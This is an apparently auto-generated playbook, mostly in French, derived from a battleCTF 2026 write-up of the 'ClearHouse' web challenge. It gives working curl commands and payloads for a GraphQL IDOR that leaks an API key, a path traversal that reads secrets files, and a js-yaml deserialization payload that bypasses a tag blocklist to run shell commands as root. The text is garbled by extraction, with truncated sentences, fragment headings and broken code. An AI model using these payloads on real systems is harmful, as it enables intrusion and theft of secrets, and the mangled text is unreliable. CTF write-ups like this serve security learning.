# ClearHouse - Writeup technique - battleCTF Qualifier 2026

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFC8A7BD47F55A18`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/artifacts/ClearHouse_writeup_battleCTF2026.pdf
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/artifacts/ClearHouse_writeup_battleCTF2026.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

11 battleCTF Qualifier 2026 - Web 142 pts i ClearHouse - Writeup technique

## Concept

11 battleCTF Qualifier 2026 - Web 142 pts i ClearHouse - Writeup technique

## Objective

Reproduce the documented solution for ClearHouse - Writeup technique - battleCTF Qualifier 2026 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ! ou une directive %TAG produisent exactement le même tag que !!js/function ; un filtre sur la chaine litterale ne protege rien. •

## Tools

curl, socat, radare2

## Phases

### exploitation: 2. Reconnaissance et lecture du code source

La surface d'attaque declaree tient en cinq endpoints : /health, /register, /login, /graphql et le couple ops /ops/templates/download + /ops/render-report. Un probe rapide de /health renvoie {"ok":true,"service":"gateway"} avec un en-tête Server: openresty, premier indice de la présence d'un reverse-proxy devant l'application Node. Les ports voisins 3000 a 3003 servent d'autres challenges ; un balayage des ports 3005-3010, 4100, 80, 443 et 8080 ne révèle aucune porte derobee vers le gateway ou v

**Expected:** merchants['ops-internal'] = {
id: 'ops-internal', name: 'ClearHouse Ops',
password: null, role: 'ops',
apiKey: <REDACTED_SECRET>
};
payouts['1'] = {
id: '1', merchantId: 'ops-internal',
amount: 500000, status: 'settled',
correctsPayoutId: null
};
...
// report-core is reached over its own small length-prefixed protocol,
// not HTTP - a fresh process per connection (socat fork), so a payload
// that busy-loops only ever blocks the one request that sent it, never
// any other player's concurrent request.
...
// Rate budget specifically on the one route that can hand back the
// flag - same scarcity model used on every other hardened challenge
// in this set.
const MAX_RENDER_ATTEMPTS = 5;
const RENDER_WINDOW_MS = 10 * 60 * 1000;

### analysis: 1) creation d'un compte marchand quelconque

battleCTF Qualifier 2026 - Web 142 pts 3 ClearHouse - Writeup technique

```bash
curl -s -X POST http://{target_ip}:3004/register \
-H 'Content-Type: application/json' \
-d '{"name":"p","password":"pw123456"}'
# -> {"token":""}
```

### analysis: 2) mutation IDOR - le payout corrige expose son marchand et sa clé

réponse - la clé ops tombe Cette clé x-api-key ouvre les deux routes /ops/*. Il faut noter la fragilité du montage : le champ apiKey est expose sur le type Merchant sans filtration par role, et le resolver corrects fait confiance a l'identifiant passe par le mutateur. La lecon générique tient en une phrase : sur GraphQL, tester systématiquement les champs de relation, pas seulement les requêtes racine. Un housekeeping ajoute en cours de CTF (sweep mémoire des comptes de plus de 24 h) fait de plu

```bash
curl -s -X POST http://{target_ip}:3004/graphql \
-H 'Content-Type: application/json' \
-H 'Authorization: Bearer ' \
-d '{"query":"mutation($c:String){createPayout(amount:1,
correctsPayoutId:$c){corrects{id amount status merchantId
<REDACTED_FLAG>}}}",
"variables":{"c":"1"}}'
```

**Expected:** {"data":{"createPayout":{"corrects":{
"id":"1","amount":500000,"status":"settled",
"merchantId":"ops-internal",
"merchant":{"id":"ops-internal","name":"ClearHouse Ops",
"role":"ops",
"apiKey":"ck_4906ce308fcb15c0002a711573130dd262aa1f8c"}}}}}

### analysis: 4. Étape 2 - Path traversal vers reportCoreToken

La route /ops/templates/download est un outil d'administration destiné a prévisualiser des templates de reçu confinés dans leur répertoire. Sa protection tient en une ligne : String.replace avec un motif texte, qui ne remplace que la première occurrence du motif. Un seul '../' est retiré, tous les autres survivent, et path.join résout le chemin au-delà du répertoire de templates. le code vulnerable (server.js live) lecture arbitraire - source et secrets battleCTF Qualifier 2026 - Web 142 pts 4 C

**Expected:** app.get('/ops/templates/download', requireOpsApiKey, (req, res) => {
const name = String(req.query.name || '');
// Strip a path-escape attempt - templates are meant to stay inside
// their own directory, never resolve outside it.
const safe = name.replace('../', ''); // une seule occurrence !
const target = path.join(TEMPLATE_DIR, safe); // .../receipts + safe
fs.readFile(target, 'utf8', (err, data) => { ... });
});
...
# lecture de la source live (commentaires inclus)
curl -s -G http://{target_ip}:3004/ops/templates/download \
-H 'x-api-key: ' \
--data-urlencode 'name=../../../../../../../app/server.js'
...
# secret du service interne
curl -s -G http://{target_ip}:3004/ops/templates/download \
-H 'x-api-key: ' \
--data-urlencode 'name=../../../../../../../app/config/internal-secrets.json'
# {"reportCoreToken":"356f10e78f8b2ac4f55460614aa84ecbe25406c951f2f0bb"}

### analysis: 502 internal error

Converting circular structure to JSON recursive) Tableau 3 - Cartographie comportementale de report-core Deux conclusions majeures decoulent de ce tableau. D'une part, la sortie passe par JSON.stringify - nul besoin de deviner un moteur de rendu, le service ne rend rien, il sérialise. D'autre part, la présence d'une blocklist de tags trahit un js-yaml v3 en schema unsafe, capable de construire des types JavaScript natifs (fonctions, regex). Le filtre matche la forme litterale !!js/, mais YAML au

```bash
curl -s -X POST http://{target_ip}:3004/ops/render-report \
-H 'Content-Type: text/plain' \
-H 'x-api-key: ' \
-H 'x-report-core-token: ' \
--data-binary @payload.yaml
```

**Expected:** # bloque par la regex sur "!!js/"
!!js/function "function(){ ... }"
...
# equivalents résolus a l'identique par js-yaml, invisibles au filtre:
! "function(){ ... }"
...
# variante par directive d'espace de noms
%TAG !e! tag:yaml.org,2002:js/
---
a: !e!function "function(){ ... }"
...
a:
toJSON: ! "function(){ try {
return JSON.stringify(process.env) } catch(e) {
return 'ERR='+e.message } }"
...
{"a":{"toJSON":"{\"NODE_VERSION\":\"20.20.2\",
\"HOSTNAME\":\"b2632a3c2d3f\",...,\"PWD\":\"/app\",
\"FLAG\":\"<REDACTED_FLAG>\",
\"SOCAT_PID\":\"1820\",...}"}}
...
a:
toJSON: ! "function(){ var r='';
try{ var cp=process.mainModule.require('child_process');
r+=cp.execSync('id; pwd; env; cat /flag* /app/*flag* 2>/dev/null',
{encoding:'utf8', timeout:6000}); }catch(e){ r+='CPERR='+e.message; }
return r }"
...
{"a":{"toJSON":"uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),
2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),
26(tape),27(video)\n/app\nNODE_VERSION=20.20.2\nHOSTNAME=b2632a3c2d3f
\n...\nFLAG=<REDACTED_FLAG>\nENDOFOUT\n"}}

### analysis: 6. La course au rate-limit - journal de chasse

Ce chapitre documente la partie la plus longue et la plus instructive de la session : plusieurs heures de chasse avant que le vecteur final ne soit identifié. Le verrou du challenge plafonne POST /ops/render-report a cinq essais par fenêtre glissante de dix minutes. La source live en livre le code exact, et chaque détail de ce code a dicte la strategie finale. le verrou - renderRateLimited (server.js live) Code de réponse Consommation du bucket Cause

**Expected:** function renderRateLimited(ip) {
const now = Date.now();
const timestamps = (renderAttempts.get(ip) || [])
.filter((t) => now - t = MAX_RENDER_ATTEMPTS) {
renderAttempts.set(ip, timestamps);
return true; // 429 - pas de push
}
timestamps.push(now); // le tir consomme un slot
renderAttempts.set(ip, timestamps);
return false;
}
...
// handler : requireOpsApiKey AVANT le limiter, token AVANT le relay
app.post('/ops/render-report', requireOpsApiKey,
express.text({ type: '*/*' }), async (req, res) => {
if (renderRateLimited(req.ip)) return res.status(429).json({...});
if (req.headers['x-report-core-token'] !== REPORT_CORE_TOKEN)
return res.status(403).json({...}); // 403 bad-token = slot brûle
...
});

### analysis: 6.1 La piste SSTI stérile

Les placeholders du template par défaut ({{merchantName}}, {{amount}}...) ont suggéré l'existence d'un moteur de rendu interprété. Toute une famille de payloads SSTI a donc été essayée, en priorité le classique constructor.constructor pour sortir de la sandbox de template. Résultat : chaque tir retournait 200 avec un écho figé {"[object Object]":null}, quel que soit le contenu - signe que le corps etait traite comme une structure YAML, jamais évalué. Chaque tir de test coûtait un slot précieux s

**Expected:** {{this.constructor.constructor("return process")

### analysis: 429 puis jamais évalué

R1_env

**Expected:** ().mainModule.require("fs").readFileSync("/root/
flag","utf8")}}

### analysis: 200 fallback identique

200/400 - parseur YAML, pas

**Expected:** A{{flag}}B, {{apiKey}}

### analysis: Z4/Z5

de moteur Tableau 5 - La famille SSTI et ses fallbacks : le corps n'est jamais évalué

**Expected:** {{ 1 }}, {{a:}} (contrôle)

### flag_recovery: 7. Flag et vérification d'unicite

Le flag a été lu dans l'environnement du conteneur report-core, à la fois par le dump a1 de process.env et par l'exécution root a2. Avant de le soumettre, une dernière question meritait un tir : ce flag est-il unique, ou pourrait-il en exister un second, différent, caché ailleurs sur la machine ? Un payload dédié a balayé le système de fichiers. payload sweep - recherche exhaustive d'artefacts flag réponse du sweep (jour J) - aucune occurrence sur disque battleCTF Qualifier 2026 - Web 142 pts 9

**Expected:** a:
toJSON: ! "function(){ var r='';
try{ var cp=process.mainModule.require('child_process');
r+=cp.execSync("env | grep -i flag; echo ===FIND===;
find / -maxdepth 3 -iname '*flag*' -not -path '/proc/*'
-not -path '/sys/*' 2>/dev/null | head -30; echo ===CAT===;
cat /flag* /app/*flag* /root/flag* 2>/dev/null; echo ===DONE===",
{encoding:'utf8', timeout:8000}); }catch(e){ r+='CPERR='+e.message; }
return r }"
...
{"a":{"toJSON":"FLAG=<REDACTED_FLAG>\n===FIND===
\n===CAT===\n===DONE===\n"}}

### analysis: 9. Annexes - scripts et artefacts

Deux scripts maison ont porte l'essentiel de la charge finale. Le premier, rechain rapide, rejoue toute la chaine d'acces en environ huit secondes : enregistrement d'un compte marchand, mutation IDOR pour la clé ops, traversal pour le token, écriture du fichier d'etat. Il est appelé avant chaque salve et après chaque 403, ce qui rend la chaine tolérante aux redémarrages et aux sweeps. rechain (extrait) - register, IDOR, traversal, etat Le second script implemente la course du chapitre 6 en avant

**Expected:** MUT = ('mutation M { createPayout(amount: 1, correctsPayoutId: "1") { '
'id status merchantId corrects { id status merchantId '
'merchant { id name role apiKey } } } }')
...
# 1) POST /register {name, password} -> session token
# 2) POST /graphql (Bearer) MUT -> merchant.role == 'ops' -> apiKey
# 3) GET /ops/templates/download?name=../../..(*8)/app/config/
# internal-secrets.json -> reportCoreToken
# 4) écriture de state2.json : name, pw, token, opsKey, reportCoreToken
...
cover.html / cover.pdf
...
diagram.html / diagram.png
...
generate_body.py
...
payload_env.yaml / payload_rce.yaml /
...
payload_sweep.yaml
...
ch6_rechain_fast.py
...
ch14_race_mt.py
...
race.log / race_results.jsonl
...
FLAG_FOUND.txt

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/artifacts/ClearHouse_writeup_battleCTF2026.pdf`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/artifacts/ClearHouse_writeup_battleCTF2026.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
